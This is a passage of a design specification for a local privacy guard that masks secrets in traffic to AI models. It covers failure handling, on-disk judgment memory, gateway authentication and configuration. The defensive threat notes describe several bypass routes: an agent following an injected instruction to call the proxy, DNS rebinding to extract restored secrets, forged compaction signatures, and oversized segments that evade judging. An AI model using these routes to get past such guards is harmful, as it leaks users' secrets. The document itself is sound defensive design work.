    then forward-mapped and sent. TypeScript's engines say so with `EngineUnavailable` (aam-pi's
    wasm that can't be loaded, the browser extension's background that doesn't answer); whatever
    else an engine throws is a failure on the text. quis's and Python's engine is built in, so
    there `open` changes nothing without a hosted gate, but for a typed prompt at a hook's
    deadline (§8.1).
  - **The hosted gate** (hybrid mode) is out of reach or too slow, refuses the key, limits the
    rate, or the account has no plan: `hosted.timeout`, `hosted.unreachable`,
    `hosted.unavailable`, `hosted.unauthorized`, `hosted.rate_limited`, `hosted.paused`,
    `hosted.no_plan`, and the sync problems. The local verdict is sent.

  Where a failure could be either, the text is refused, with the signal and the words that
  `closed` uses: the gate failed on the item (500, or `internal`) or gave an answer that doesn't
  fit it (`hosted.invalid`), the item is over its limit (`hosted.too_large`), or the gate or
  something on the way refused the request, perhaps for the text in it (`hosted.refused`,
  `hosted.blocked`). `hybrid.json` `open_cases` lists every signal, and `requests.json` has the
  engine's failure under both modes.

## 6. Privacy rules — invariant #2, applied to plugins

- Maps, originals and raw prompts live in process memory for the session, nowhere else: no
  disk, logs, crash reports, telemetry, analytics, `chrome.storage`, `localStorage`, or
  IndexedDB. In the browser extension the session and its maps live in the tab's content
  script; the background, which hosts the engine, is stateless. A reloaded tab loses its map;
  restore then reports "unavailable" for that conversation rather than persisting anything.
- **Judgment memory** (decided 2026-11-15; built in quis, and in aam-pi since 2026-11-17, §1
  never judged twice). So that a restarted or resumed session doesn't judge again what it
  already judged, quis and aam-pi keep, on the user's own machine only, **keyed fingerprints** of
  judged texts with the outcomes that need no map, per conversation, in one store and one format
  (`conformance/aam/judgment_memory.json`, run by Rust and TypeScript). Never text, a map or an
  original.
  - **What a record holds:** a fingerprint, HMAC-SHA-256 under a per-machine key over
    length-prefixed fields, and a value sealed with ChaCha20-Poly1305 (the key from HKDF-SHA-256,
    the fingerprint as associated data, so a value can't be read without the key or moved onto
    another fingerprint). The value is an outcome: unchanged, edited (`[REDACTED]` or removed
    spans, as byte offsets and a marker), or rejected, with signal names. A judged text yields at
    most two records: a **local** one, keyed by the local version vector (gate-core's and
    aam-core's build ids, the latter with the compiler and quis's reading of the gate's
    answers, the role, the role's whole policy with
    its terms, the file's terms and `names`, the synced terms' content, the circuit's path and the
    packs and sets it names), the policy and the text; and a **hosted** one, keyed by the gate's
    `judging_version`, the merge rules (a digest of the merge's conformance vectors), the
    client's build, the policy, the target model, the local placeholders and the locally cleaned
    text. TypeScript's records are its own: its local vector names its engine family, the wasm's
    SHA-256 (an engine without one, a test's or a caller's own, is never remembered), its client
    build (a digest of the package's module files, its version and Node's), the role, the
    config's policies, terms and `names`, the synced terms' content and no circuit; the policy
    version is the engine's. An upgrade of quis, of the package or of Node therefore judges again,
    once.
  - **Never stored:** an outcome whose output carries a placeholder (judged again locally, its
    map rebuilt in memory; its cleaned text still finds the hosted record, so there is no hosted
    call), any failure (`hosted.*`, `engine.*`, `config.*`, `aam.*` signals), a text over
    `max_segment_bytes`, open's local verdict after a hosted failure, and any hosted record from
    a gate that names no `judging_version`. A record that is torn or doesn't open is skipped,
    never trusted.
  - **Where:** `~/Library/Caches/app.archangelmichael/judgments/` on macOS,
    `$XDG_CACHE_HOME/quis/judgments/` (default `~/.cache/quis/judgments/`) elsewhere, or
    `judgment_memory.dir` / `QUIS_JUDGMENT_MEMORY_DIR` (§7): a 0700 directory (a directory
    readable by others is refused, never chmodded), one 0600 file per conversation named
    `<integration>-<HMAC of the conversation id>.jm`, so a reader learns how many conversations
    each integration has, never which. The key is in the default (login) Keychain on macOS (a generic
    password, service `app.archangelmichael.judgment-memory`, account `aam-jm/1`, made and read
    through `/usr/bin/security`, never in an argument) only when that needs no dialog: first,
    without any UI, quis checks for a default keychain of the user's (a regular file the user
    owns) that is unlocked (the Security framework, in-process, with user interaction off); then
    it names that keychain in every item call. Otherwise, and whenever
    `QUIS_JUDGMENT_MEMORY_KEYCHAIN=0` (an environment variable, never configuration; tests and
    automation set it), the key is a 0600 `key` file in the directory, silently, and `quis memory
    status` says why. A key file made while the Keychain couldn't be used moves into it once it
    can (the same key, so nothing is judged again), and a key file left beside the Keychain's key
    is removed. Each `security` run has 3 s and its own process group; a hook that gives up on
    its memory stops the runs it started. A keychain that locks, or whose file goes away, between
    the check and the item call can still make macOS ask; quis never waits on that dialog.
    **aam-pi**, in Node, can't make that check and never runs `security`. Once per pi process, when
    it opens the store (at the first session start; again at the next if opening failed), it asks
    the local quis: `quis memory integration-key --protocol aam-jm-key/1 --dir <dir>` (hidden)
    makes quis's own decision and reconciliation above, checks the directory as the store does,
    and prints one line on stdout, `aam-jm-key/1 <keychain|file> <64 hex>`; the key travels only
    on that pipe, and any other protocol, or a directory that isn't absolute or private, prints
    nothing there. Which quis: the first safe one among `$QUIS_BIN`, `/opt/homebrew/bin/quis`,
    `/usr/local/bin/quis`, `~/.local/bin/quis`, `~/.cargo/bin/quis` and the Claude Code plugin's
    (`${CLAUDE_PLUGIN_DATA}/bin/quis`, else `<CLAUDE_CONFIG_DIR or ~/.claude>/plugins/data/
    quis-archangel-michael/bin/quis`), then in `PATH` (safe: an executable regular file owned by
    the user or root and writable by no one else, in a folder that is the same (its own folder
    only), before and after its links, and never under `node_modules`). It is run only if its
    bytes hold the protocol string (read, never run; at most 512 MiB), so a quis older than the
    protocol is never started. If the first safe quis predates the protocol, aam-pi doesn't look
    further and uses `pi.key`, so an older quis earlier in that order (one in `/usr/local/bin`, say) keeps a
    newer one from being asked. It gets 5 s in its own process group, killed with it on a
    timeout. A key from quis replaces
    aam-pi's own key file. Without such a quis, a timeout, a malformed answer, a non-zero exit,
    or with `QUIS_JUDGMENT_MEMORY_KEYCHAIN=0` (quis is then never run), aam-pi uses its own 0600
    `pi.key` in the directory (made with a temporary file and a link, so a racing process's key
    wins; refused unless it is a regular 32-byte file of the user's with no permission for group
    or others, never followed through a link). quis's reconciliation never touches `pi.key`, so a
    pi restart keeps its memory; a key from quis later replaces it, and pi's earlier records are
    then judged once more. `pi.key` is
    protected by its mode only (and disk encryption).
  - **Which conversations:** `quis proxy` and `quis run` (Claude Code by
    `x-claude-code-session-id`, Codex by its `session-id`, never the default session), the
    Claude Code hook (its `session_id`; the store opened within 50 ms, or 120 ms while the key
    is checked for or found in a usable keychain, or not at all) and the
    sidecar (the session `begin` names), on by default; pi (aam-pi, integration `pi`: one
    conversation per pi session, by `sessionManager.getSessionId()`, opened and loaded at
    `session_start` for every reason within 2 s, after which pi goes on and the store attaches when
    ready; written at `session_shutdown` within 1 s), on by default for pi's own load of the
    extension (a caller that passes its own engine or config opts in with `memory`). A pi session
    with no file (`--no-session`) is never remembered. A session whose header names a parent (a
    fork, resumed or not) also reads its ancestors' conversations, up to 8 levels, and copies the
    records it uses there into its own file, so it keeps them after theirs expire. Never `quis
    gateway`. `@archangelmichael/aam` gives other callers the store (`JudgmentMemory` from
    `@archangelmichael/aam/node`, an `Aam`'s `memory` option); the AI SDK middleware and the
    browser extension keep none, and the Python package parses the configuration (§7) but keeps no
    store yet.
  - **Bounds:** 16 MiB per conversation and 256 MiB in all (least recently used out); a
    conversation unused for 30 days is deleted at a later start (at most 1,000 files looked at,
    at most once an hour). Appends and compaction take file locks; concurrency can lose
    records, never forge them.
  - **Clearing:** `quis memory status` counts it per integration, pi's included (counts only,
    and it names `pi.key` when that is there), `quis memory clear` deletes it, the key and
    `pi.key`, and `quis setup codex --undo` deletes Codex's conversations, `quis setup
    claude-code --undo` or `quis setup claude-code-plugin --undo` Claude Code's (the hooks and the
    sidecar share them); the key stays. In pi, `/aam forget` (also `forgetPiMemory()`) deletes
    every pi session's conversations, whether memory is on or off, and what this session hadn't
    written yet; the keys and quis's conversations stay. Removing the package (`pi remove`) runs
    nothing: `/aam forget` first. quis and aam-pi expire each other's conversations by the same
    rules. Running quis and pi processes keep what they hold until they stop.
  - **Nothing derived from it leaves the machine.** The hosted gate is asked for its
    `judging_version` only (once per policy and target model, again after 5 minutes, within 1 s
    and without retries; a failure before any verdict named a version means nothing remembered
    is used; after one, that version serves until the next ask).
  - **The limit:** a process running as the user can read the key (the Keychain item gives it
    to `security` without a prompt) and the store, so it can test exact guesses of whole texts
    or forge records that let a chosen text pass unjudged in later sessions; it can do worse
    directly, as with a key `quis login` stored. Someone who copies the store without the key
    learns only counts, sizes and times. On Linux the key file has no protection at rest beyond
    disk encryption, and neither has aam-pi's `pi.key` anywhere. Asking quis for the key adds no
    power: a process of the user can already read the Keychain item through `security`, or the
    key file. aam-pi takes the same locks as quis on macOS (`flock`, through `open(2)`'s
    `O_SHLOCK`/`O_EXLOCK`); on Linux it takes none, so an append racing a compaction can lose
    records, never forge them.
- Logs and debug output may contain counts, signal names, placeholder categories, policy ids
  and latency — never values. Every implementation tests this with a canary secret: run with maximum
  logging and assert the canary appears in no log line and no file.
- No network traffic except the upstream model request, the hosted gate in hybrid mode (its
  judging calls, its policy-sync reads and, for judgment memory, its judging version), and for `quis gateway` with `auth.oidc.jwks_url` the identity
  provider's key set (no request data). **Planned (§10; until a release can join a team, the sentence
  before this one holds):** in a team also the four calls to `/v1/computers`, which carry the code or the
  computer's key, the name the person typed, quis's version, how quis stands here and, once the person was
  told, a finished day's counts. Never a text.
- **What leaves the machine in hybrid mode** (§1): only the locally cleaned text of each judged
  segment — the local engine's output, what it detected replaced by placeholders — with the
  role's built-in policy id and `target_model`. Personal data the local engine does not detect
  (addresses, dates other than a date of birth, health details; personal names unless `names` is on) is sent as written.
  Never an original the engine replaced, a placeholder map, a custom term's value, a header, a
  file path, an environment variable, or anything of a segment the local engine rejected. The
  API key goes only in `Authorization` to `remote.url` (no redirects), never in an argument, a
  log or an error. No implementation uses an ambient proxy for the hosted gate (TypeScript uses
  `node:http` agents without `proxyEnv`, so `NODE_USE_ENV_PROXY` does not apply); `quis
  gateway` uses its `upstream.proxy` and `upstream.ca_bundle`. `quis run` removes the variable
  `remote.api_key_env` names from the wrapped tool's environment. `quis hook` and the sidecar
  need the key in Claude Code's own environment, and a key `quis login` stored is a file an
  agent's shell can read: on a device, prefer a key the quis process alone holds. Both policies
  must obfuscate sensitive data locally (`aam.user` or `aam.document`): a policy that only
  reports it would let it leave, so it is an invalid config with `remote.url` set. **Policy
  sync** (`remote.sync`) only reads, with a key that has the `sync` scope: the account's custom
  terms (`GET /v1/terms`, asked with `If-None-Match`, so an unchanged list is a 304 with no
  body) are applied locally before anything leaves and kept in memory only; nothing is
  uploaded, so a HIPAA account's local-only terms never leave (its synced list is empty). For
  AAM, "policy sync" means the account's custom terms; the account's published policies are
  read for the log only (by long-running commands) and apply to direct API calls, never to
  local judging. **Planned (§10):** a computer that its person has added to a team also follows the
  team's guardrails, which are no policy of the account's: they come signed, by calls of their own, with
  or without `remote.url`; they can only make judging stricter; and they are kept on the computer, the
  team's own words included, so that they hold offline. A sync read is retried like a judging call (§1), so a 429 at start is asked
  again before the fail-mode rule; without a usable copy the sync tries again after 1, 2, 4 and
  8 s, then every 15 s (every 15 s at once for a refused key, a missing `sync` scope, a 403 the
  gate didn't write, or an account without a plan or with its trial used up), and a periodic re-sync that still fails keeps the last copy; it never blocks
  judging. A retry sends the same request again: nothing new leaves the machine. Every
  implementation tests this with a canary: no original reaches the hosted
  gate across its request shapes, and forged hosted answers are refused.
- **Only your tool may use the shield** (decided 2026-10-03). A local proxy serves exactly the
  process it was started for. It refuses (403) any request whose `Host` is not
  `127.0.0.1:<port>` or `localhost:<port>`, any request carrying `Origin` or `Sec-Fetch-Site`
  (browsers), and every `OPTIONS`; strips `access-control-*` headers from responses; and requires
  an unguessable per-session token in the path of the base URL it gives its child (`quis run`) —
  for `quis proxy`, a printed token, `QUIS_PROXY_TOKEN`, or a token file (`--token-file`: a
  regular file of the user's own, not a symlink, with no permissions for group or others (mode
  600 or stricter)). Otherwise a web page (DNS rebinding) or another local user could ask the
  model to repeat `SECRET_1` and read the restored original.
  The token travels only through environment variables and files with private permissions — never
  in command-line arguments, which other local users can read (`ps`, `/proc/<pid>/cmdline`). **The
  wrapped tool's own subprocesses share the shield:** a shell tool inherits the base URL and token,
  so an agent that follows an injected instruction can call the proxy itself; the proxy cannot tell
  the tool from its subprocesses. Taint (§4.5) does not stop an agent with a shell — say so
  wherever taint is described.
- **`quis gateway` serves authenticated principals only** (decided 2026-10-07). An organisation runs
  it itself for Claude Desktop and Cowork in third-party inference mode; Archangel Michael never
  hosts it.
  - **Refused (403) before anything is read:** a `Host` that is not one of `listen.public_hosts`
    (DNS rebinding), any request carrying `Origin` or `Sec-Fetch-Site`, every `OPTIONS`, and every
    route outside the allowlist (§8.1).
  - **A gateway credential, before any body is read:** a token listed by its sha256 in a private
    tokens file (compared in constant time); an OIDC JWT validated offline (RS256 or ES256 only,
    never `none` or HS*; `iss`, a required `aud`, `exp` and `nbf` with a bounded skew; the
    principal from `oid`, else `sub`, named by its claim); or a front gateway's shared secret,
    which alone makes its `x-claude-gateway-user-id` header count — exactly one value, one plain
    identifier, else 401. Anything else gets 401 before anything is judged. A claude.ai
    subscription login is never a gateway credential, and an `anthropic-beta` value listed in
    `policy.subscription_markers` gets 403.
  - **Credentials never go upstream.** Client headers are an allowlist: `anthropic-*`,
    `x-claude-code-*` and `x-stainless-*` (never a name containing `key`, `token`, `secret`,
    `auth`, `cookie` or `password`), `content-type`, `accept`, `user-agent`, `x-app`, and the exact
    names an admin lists in `upstream.forward_headers` (credential, transport, identity and
    `x-quis*` names are refused there). Everything else is dropped: the client's `authorization`
    and `x-api-key`, other credentials, identity, client-address and tracing headers. quis sets the
    organisation's credential from the config, `host`, `content-length`, `accept-encoding:
    identity` on judged routes and the static `upstream.headers`; an upstream's `set-cookie` never
    reaches a client. `upstream.forward_client_credential: true` (tokens or OIDC only, for chaining
    in front of a gateway that checks the same credential) forwards the one credential header the
    caller presented, never both.
  - **Sessions:** keyed (principal, `x-claude-code-session-id`), so a request reaches only its own
    principal's sessions; requests without the header share a per-principal default session with a
    short idle TTL.
  - **Tools fail closed:** only custom tools, the dated client-executed tool types and tool search
    pass; any other tool type is refused (400), in `tools` and in mid-conversation `tool_addition`
    definitions — a provider-executed tool's results would reach the model unjudged
    (`policy.server_tools: allow` turns this off).
  - **Compaction** (decided 2026-10-08): every compaction block's text is judged. An unsigned one could have been written
    by the client, so it is judged as a document and forward-mapped. A signed or encrypted
    compaction block (a summary the API wrote) is forwarded unchanged — the same JSON value; the
    body is re-serialized, as for every judged request — because quis cannot edit it without
    breaking its signature. It is judged read-only, once per session: when quis would change its
    text, the gateway logs one warning with categories and counts only, the first time the block
    appears in that session. The session remembers each signed block it has judged as a digest and
    counts (at most 64, within its memory budget; never text), and nothing else in the session
    changes: no placeholder is added or numbered, nothing is tainted or cached. Limits: a client
    that forges a signature can send text unjudged, as with thinking blocks, which are forwarded
    unjudged — quis judges what people and tools put into a conversation, not a client built to
    evade it; and because a signed block never taints, a summary that records an earlier injection
    taints nothing in a session that was lost and started over (a restart or an eviction).
  - **Resources:** bodies are capped (32 MiB) and so are their JSON values (2 million, counted as
    the body arrives, before it is parsed). Each request's in-flight memory — 4 × its length before
    its body is read, then what parsing it will take (80 bytes per JSON value, 320 per object or
    array) before it is parsed — comes out of a per-principal and a total budget. Bodies are parsed
    only behind a judging permit. Judging permits are shared elastically and fairly: while no one
    waits, a free permit goes to whoever asks; once they run out, each permit that comes back goes
    to the oldest waiting principal holding fewer than half of them, else to the oldest waiter.
    Request heads, idle keep-alive connections, TLS handshakes, stalled bodies and whole uploads
    have timeouts, and connections are capped in total and per client address. A gateway with an
    invalid configuration reads at most 64 KiB of any body, within 10 s.
  - **Logs and network:** one line per request with route, status, latency, verdict, counts, signal
    names and keyed hashes of the principal and the session ID (an HMAC under a per-process random
    key) — never text, values, tokens, emails or headers. The upstream's network proxy and extra
    trust roots come from the config only; the ambient proxy and CA variables are ignored.
- **Panics print no message.** Rust string-slicing panics quote the text being sliced, so every
  implementation installs a hook that prints a fixed message (at most the code location) — never
  the panic payload.
- Through `quis run`, `quis proxy` and the in-process plugins, auth headers and API keys are
  forwarded untouched and never logged; `quis gateway` replaces them (its rules above).
- Status and exit summaries report counts only, quis's in a person's words (the site's four results, §8.1),
  e.g. *checked 42 prompts and 3 tool results and documents in 45 requests · 3 values masked (SECRET ×2,
  EMAIL ×1) · 1 removed from tool results · quis writes nothing to disk* — "quis writes", because the host tool may store restored text itself (pi's
  session file, the page DOM). In hybrid mode they count the hosted calls retried beside the
  hosted errors (*2 hosted calls retried (3 retries)*). With judgment memory on they also say *N
  remembered (not checked again)*. The last part says what is kept on the machine: *quis writes
  nothing to disk*, or *quis keeps no text on disk (only fingerprints of what it checked and counts
  of what it did)*, each of the two named only where it is kept.
- **Counts of its own work** (decided and built 2026-12-23). quis and aam-pi write down what they
  did, by count and type, on this machine only, so that `quis activity` and quis's desktop app
  can show it. (Planned, §10: in a team that has turned on its numbers, a finished day's sums also go to
  the team, once this computer has told its person. The lines themselves stay here.) The format is `conformance/aam/activity.json`. `apps/aam/aam-activity` writes and
  reads it, and `packages/aam` writes it for pi.
  - **What a line holds:** the time, the tool (`claude-code`, `claude-code-proxy`, `codex` or
    `pi`), what happened, and, as it applies, where the text came from (`prompt`, `tool_result`,
    `context`, `system`), a reason from a fixed list, and numbers by kind. What happened is one of:
    - `judged`: how many texts were checked, and how many on the hosted gate too;
    - `masked`: how many new values were replaced, by kind (`SECRET`, `EMAIL`, `PHONE`, `CARD`,
      `IBAN`, `SSN`, `ACCOUNT`, `ROUTING`, `PASSPORT`, `LICENSE`, `TAXID`, `DOB`, `RECORD`, `NATIONALID`,
      `PERSON`; every category of the user's own is `CUSTOM`), seven kinds a line at most;
    - `cut`: from how many texts an attack was cut, by the kind of rule (`pattern`,
      `structural`, `statistical`);
    - `blocked` and `stopped`: a prompt not sent, a tool call not run, and why; of a call also
      whether it was a file change, a command or another;
    - `held_back`, `failing` and `recovered`: values stay out of tool calls from here on;
      nothing can be judged; judging works again.
  - **Never in it:** text, a value, a placeholder with its number, a file name, a path, a folder,
    a command, a URL, a session or account id, a custom term or its category, or a digest of any
    of these. The code that writes takes closed lists of names, so no field can hold a text.
  - **Two kinds of file,** each named by a process number and when that process started.
    `days/<YYYY-MM-DD>/<pid>-<start>.jsonl` holds the lines of one UTC day. `judged` and `masked`
    are added up per minute; the rest is written as it happens, at most 60 lines a minute, and
    added up beyond that. `live/<pid>-<start>.json` is there while a process judges for a session:
    whether it is `protected`, `held_back` or `failing`, since when and why, its counts so far,
    and, while it is failing, what becomes of prompts (`prompts`: `pass` or `refused`, by its own
    `fail_mode`; always `refused` with an invalid configuration, and after a failure the text may
    have caused, §5). One text that the hosted gate fails on or refuses beside others that got their
    verdicts isn't `failing`, nor is the first one that it fails on alone (`hosted.invalid`): the
    second is, with no verdict in between. A reject that stands for the gate's own engine failing
    (`engine.error`) counts as such a failure, not as a verdict. It goes when the process ends. A
    proxy has one from its first conversation until none was used for `--session-ttl`.
  - **Where:** `~/Library/Application Support/app.archangelmichael/activity/` on macOS,
    `$XDG_STATE_HOME/quis/activity/` (default `~/.local/state/quis/activity/`) elsewhere;
    `QUIS_ACTIVITY_DIR` (an absolute path) moves it. Folders are 0700, files 0600. Where one of
    them is a link, somebody else's or open to others, nothing is written, and judging goes on.
    On macOS quis marks the folder as not to be backed up, as `tmutil addexclusion` does; another
    backup program may not heed that.
  - **30 days:** a day goes once it is 30 days old. That happens at every start of a sidecar, a
    hook, `quis proxy`, `quis run` or pi, whether it counts or not, and at midnight UTC in one that
    counts and runs on. The desktop app does it once a day.
  - **On by default** for the sidecar, the hooks, `quis proxy` and `quis run`, and for pi's own
    load of aam-pi. Never for `quis gateway`, `quis judge`, `quis pipe`, Python, the AI SDK
    middleware or the browser extension. A caller of the TypeScript packages opts in (an `Aam`'s
    `count` option, aam-pi's `activity`).
  - **Off:** `activity.local: false` (§7) counts nothing, and the next such start deletes what is
    there. `QUIS_ACTIVITY=0` speaks for one process: it counts nothing, and what others counted
    stays. A process that runs already goes on counting until it ends.
  - **Clearing:** `quis activity clear` deletes every day; a running session keeps its live file
    until it ends. `quis uninstall` deletes them all.
  - **It never gets in the way.** A note costs a short lock; a thread of its own does the disk
    work, every failure is silent, and what can't be written is lost.
  - **What isn't counted:** a call the user is asked about, a request through the proxy without a
    conversation id, `quis setup`'s tests, and what the mod refuses while its sidecar is gone. A
    text that comes again in a session isn't counted again, and one whose judgment was remembered
    from an earlier run counts as checked only. Where only the shell hooks judge there is no live
    file, and nothing is masked.
- **Restore is exposed to whoever shares the session.** In-process plugins have no caller to
  authenticate: anything that can put text through the same session can get restored the
  placeholders the plugin emitted into that traffic (since 2026-10-03, never ones it did not emit,
  §4.5) — the browser restores placeholders it emitted into the conversation wherever they appear
  under the conversation root (including text the page's own scripts write, and the page sees raw
  composer text before AAM runs); one AI
  SDK middleware instance shared by many users shares their originals (use per-call sessions);
  other pi extensions see restored messages. Document this per integration.
- **An invalid config fails closed, whatever `fail_mode` says** (decided 2026-10-03, all
  languages): judge nothing, block every send with signal `config.invalid` and a reply that lists
  the problems without echoing any value — never fall back to defaults, which would silently drop
  the user's custom terms. The reply is the rejection reply with a problems line (fields, rules and
  line numbers only — never values or user-written keys; a YAML parse error is one problem without
  the parser's message, which quotes the file):

  ```
  Archangel Michael blocked this prompt. It never reached the model.
  Signals: config.invalid
  Problems: <problem>; <problem>
  Fix these settings and try again.
  ```

- **Oversized segments fail closed, whatever `fail_mode` says** (decided 2026-10-03, all
  languages): a segment larger than the integration's maximum (`max_segment_bytes`, a
  per-integration option, not a §7 key; default 1 MiB of UTF-8 in every language) is rejected or
  withheld with signal
  `aam.segment_too_large` — otherwise padding a prompt past the limit would bypass judging.

## 7. Configuration

One schema for every implementation. The config file is the path in `QUIS_CONFIG` (`--config`
in quis), which must exist; else `$XDG_CONFIG_HOME/quis/config.yaml` when `XDG_CONFIG_HOME` is
set; else `~/.config/quis/config.yaml`, on macOS too, where `~` is `$HOME` or, when `HOME` is
empty or unset, the user's home directory from the system's user database (with neither, no
default file is read, and a warning says so once). A team's guardrails (planned, §10) are in no key here:
they lie in a folder of their own beside the file, and the stricter of the two holds. A missing file at either default location
means defaults (the next location is not tried); an unreadable one, or a symbolic link to
nothing, is a problem. Precedence: flags > env (`QUIS_*`) > file > defaults. (Renamed from
`~/.config/aam/` and `AAM_*` on 2026-10-02, when the download became *Quis ut Deus*.) A key
appears once in every mapping of the file: a second one (two `fail_mode:` lines, say) is a
problem, never a replacement (`config_file.json`).

```yaml
policies:
  user: aam.user           # builtin_policy id for text the user typed
  document: aam.document   # tool results, files, fetched pages
judge_system: false
judge_tools: mcp          # mcp | all | none — which tool definitions are judged (§5); QUIS_JUDGE_TOOLS / --judge-tools
fail_mode: closed          # closed | open — what the engine itself fails on is refused either way (§5)
restore:
  tool_calls: all          # all | prose_only — restore into tool-call arguments, the default for every category; QUIS_RESTORE_TOOL_CALLS
  categories: {}           # per-category overrides of tool_calls, keys [A-Z][A-Z0-9_]*, e.g. { EMAIL: prose_only }
  taint: true              # §4.5: after an injection signal in a judged document, no SECRET restores into tool-call arguments; QUIS_RESTORE_TAINT
custom_terms:              # literals the model should never see: a list (applied on every segment), or a mapping
  - { value: "Project Falcon", category: CODENAME }   #   of named sets (below)
  - { value: "Acme Corp", category: ORG }
names: false               # personal names (sensitive.person → PERSON_n), experimental opt-in; QUIS_NAMES / --names
egress_guard: ask          # ask | deny | off — before a real SECRET goes into a tool call that may send it off this computer (below); QUIS_EGRESS_GUARD
remote:                    # the hosted gate (hybrid mode, §1): quis, the TypeScript packages and the Python package; the browser extension has none
  url: null                # https://, or http:// only to this machine (localhost, 127.0.0.0/8, [::1]); no credentials, query or fragment
  api_key_env: QUIS_API_KEY  # the variable holding the key; quis also uses the key `quis login` stored for this url
  timeout_ms: 5000         # each call to the hosted gate, its retries included, plus 1 s per 256 KiB it uploads (§1), 100–60000 (a YAML integer); quis hook fits it to its deadline
  sync: true               # sync the account's custom terms on start and every 5 minutes (§6); false: never call the sync endpoints
circuit:                   # quis only (Rust): how segments are judged (§5)
  mode: off                # off | shadow | on — off is the fixed pipeline and the kill switch; shadow runs the circuit after the fixed stage (it adds the circuit's time); QUIS_CIRCUIT_MODE
  path: null               # a circuit file instead of the built-in one (relative to this file; ~/ is home); QUIS_CIRCUIT_PATH
  timeout_ms: 2000         # a run past it stops at its next step and fails closed (10–60000)
rule_packs: {}             # quis only (Rust): rule packs a circuit's am_pack steps may name, at most 16, e.g.
#  claude-tool-abuse: { path: packs/claude-tool-abuse.json, signed: false }
upstream: {}               # quis only (Rust): labels for a circuit's target_endpoint, e.g.
#  anthropic: { provider: corp-gw }   # the Anthropic route's upstream, when it isn't api.anthropic.com
#  openai: { provider: local }        # the OpenAI route's, when it isn't api.openai.com
#  provider: local                    # or this shorthand alone: the one upstream that isn't first-party
judgment_memory:           # quis and aam-pi apply it (§6); the other TypeScript packages and Python check it and keep no store
  enabled: null            # a YAML boolean; unset: each integration's default (on for proxy, run, hook, sidecar and pi; never the gateway)
  dir: null                # an absolute path; default ~/Library/Caches/app.archangelmichael/judgments/ (macOS), $XDG_CACHE_HOME/quis/judgments/ elsewhere; QUIS_JUDGMENT_MEMORY_DIR
  ttl_days: 30             # a conversation unused this long is deleted, 1–365
  max_bytes: 268435456     # the whole store, 1 MiB to 16 GiB (256 MiB)
activity:                  # what quis and aam-pi count of their own work, on this machine only (§6; a team's daily sums, planned: §10); every port checks it
  local: true              # a YAML boolean; false: count nothing, and delete what is there
claude_code:               # where quis's Claude Code plugin stands aside (§8.1); every port checks it, only quis applies it
  exclude_dirs: []         # absolute folders; a session that starts in one, or below one, links resolved, is passed through
```

With `remote.url` set, `policies.user` and `policies.document` must be `aam.user` or
`aam.document`, and no API key for the URL is an invalid config (the Python package reads the
key from the environment only, never `quis login`'s file). With `remote.sync`, a key the gate
refuses to sync with (403: no `sync` scope; 401) is a configuration problem under `fail_mode:
closed` — fix it by creating a key with policy sync allowed, or by setting `remote.sync:
false` — and a warning under open, which goes on judging on the hosted gate with the terms in
force (the summary counts those requests; a warning comes when the sync state changes). A 402
from the sync is `hosted.paused` (`hosted_paused`: no active plan, and the trial allowance used
up; "Choose or renew a plan in the console (Plan & usage), or unset remote.url") or
`hosted.no_plan` (`plan_required`: no plan and no active trial, a new account's trial starting
once its email is verified; "Choose a plan in the console (Plan & usage), or unset
remote.url"): closed refuses with it, and the sync retries every 15 s, so a new plan resumes it.
A 403 the gate didn't write (no JSON error `code` in at most 16 KiB of its body, read under the
call's deadline: a proxy's, a firewall's or an edge's page) is `hosted.blocked`, a configuration
problem like a 403, whose message names the network and `remote.url`, never the key's scope
(`hybrid.json` `classify_cases`). A transient sync failure (a 429 or 503 that outlasted its
retries, a 5xx, a broken connection) keeps the last copy synced in this process; with none,
closed judging sends nothing until a sync succeeds (tried again after 1, 2, 4 and 8 s, then
every 15 s, §6): it refuses with `hosted.rate_limited` and its advice (§5) when the rate limit
refused the terms read to the end of its retries (quis exits 14), else with
`hosted.sync_unavailable` (exit 12; `hybrid.json` `sync_cases`); open goes on judging on the hosted gate with
the terms in force. A synced list over the hosted API's limits (1,000 terms; a value over 256 bytes or
holding NUL; a category over 256 bytes or not `[A-Z][A-Z0-9_]*`) is not applied, and the last
copy stays; a changed list applies even when `terms_version` is unchanged.

Unknown keys, at any level, are a problem. **So a program older than a key refuses the whole file,
and then blocks every prompt.** Before a new key goes into the file, update every program that
reads it: quis with its proxies and running Claude Code sessions, aam-pi with running pi sessions,
and the Python package. `quis update` changes quis, the plugin, the proxies and setup's pi
extension together (§8.1). The desktop app asks the installed quis about a file it can't read
itself. The newest key is `egress_guard` (2026-12-26).

String keys follow YAML 1.2 core: an unquoted value
YAML reads as null, a boolean or a number (`~`, `0777`, `0x1F`, `.inf`, `true`) is a problem —
quote it; `remote.url: null` means off. Unquoted `1:20`, dates, `1_000`, `yes` and `=` are
strings; a `<<` merge key is an unknown key; an explicit `!!str` tag makes the value a string
as written; a custom term with surrounding whitespace is a problem, never trimmed. A custom term
over 1,024 bytes once NFKC-normalised (gate-core's `MAX_NORMALIZED_TERM_BYTES`, the form the
engine matches) is a problem in every port and in a configuration built in code, in the list
form and in named sets, whatever its bytes as written, worded the same everywhere
(`custom_terms[0].value is over 1,024 bytes once NFKC-normalised (terms are matched in that
form)`; every such term is named; `config_file.json` `term_length_cases`); the hosted gate
refuses the same terms (422 `invalid_term`). TypeScript and Python measure with their runtime's
Unicode tables: on a Python older than Unicode 17.0 a few recently assigned characters measure
longer, so such a term can be refused there and accepted elsewhere, never the reverse.

The environment layer, one set of names in every implementation:

| Variable | Meaning |
|---|---|
| `QUIS_CONFIG` | the config file path |
| `QUIS_POLICY_USER`, `QUIS_POLICY_DOCUMENT` | the policies: `policies.user`, `policies.document` (a `builtin_policy` id) |
| `QUIS_JUDGE_SYSTEM`, `QUIS_JUDGE_TOOLS` | what is judged: `judge_system` (boolean), `judge_tools` (`mcp`, `all` or `none`) |
| `QUIS_FAIL_MODE` | `fail_mode`: `closed` or `open` |
| `QUIS_NAMES` | `names` (boolean) |
| `QUIS_RESTORE_TOOL_CALLS`, `QUIS_RESTORE_TAINT` | restore: `restore.tool_calls` (`all` or `prose_only`), `restore.taint` (boolean) |
| `QUIS_EGRESS_GUARD` | `egress_guard`: `ask`, `deny` or `off` |
| `QUIS_REMOTE_URL`, `QUIS_REMOTE_API_KEY_ENV` | remote: `remote.url` (hybrid mode, §1; the browser extension has no remote mode) and `remote.api_key_env` (the name of the variable holding the hosted gate's key; default `QUIS_API_KEY`); `remote.timeout_ms` and `remote.sync` are file-only |
